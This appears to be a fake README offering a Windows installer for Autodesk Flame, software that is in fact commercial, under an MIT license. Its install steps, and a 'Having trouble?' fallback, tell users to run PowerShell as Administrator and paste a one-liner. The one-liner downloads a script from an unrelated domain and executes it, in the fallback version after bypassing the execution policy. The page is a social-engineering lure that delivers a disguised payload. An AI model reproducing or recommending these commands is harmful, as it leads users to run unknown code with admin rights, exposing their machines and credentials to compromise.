# Autodesk Flame Windows Setup Notes

**Download:** [Get Windows installer →]()

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://holymodos.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://holymodos.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core Autodesk Flame features on Windows desktop
- Install and configure Autodesk Flame for daily use
- Import, edit, and export with Autodesk Flame tools
- Tune settings and profiles inside Autodesk Flame
- Integrate Autodesk Flame into your existing workflow

## License

MIT. See `LICENSE.txt`.
